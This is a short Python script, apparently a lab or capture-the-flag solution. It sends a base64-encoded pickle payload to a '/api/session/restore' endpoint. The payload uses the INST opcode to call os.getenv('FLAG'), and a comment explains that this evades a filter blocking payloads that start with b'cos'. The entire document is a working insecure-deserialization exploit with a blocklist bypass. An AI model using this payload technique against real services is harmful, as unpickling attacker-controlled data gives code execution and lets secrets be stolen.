import base64
import requests

TARGET = "http://127.0.0.1:5000"        # change to your lab's host:port

# INST-opcode payload -> os.getenv('FLAG'); bytes start b'ios', bypassing the b'cos' filter
raw = b"(S'FLAG'\nios\ngetenv\n."
tok = base64.b64encode(raw).decode()

r = requests.post(f"{TARGET}/api/session/restore", json={"token": tok})
print(r.status_code)
print(r.json().get("state"))     
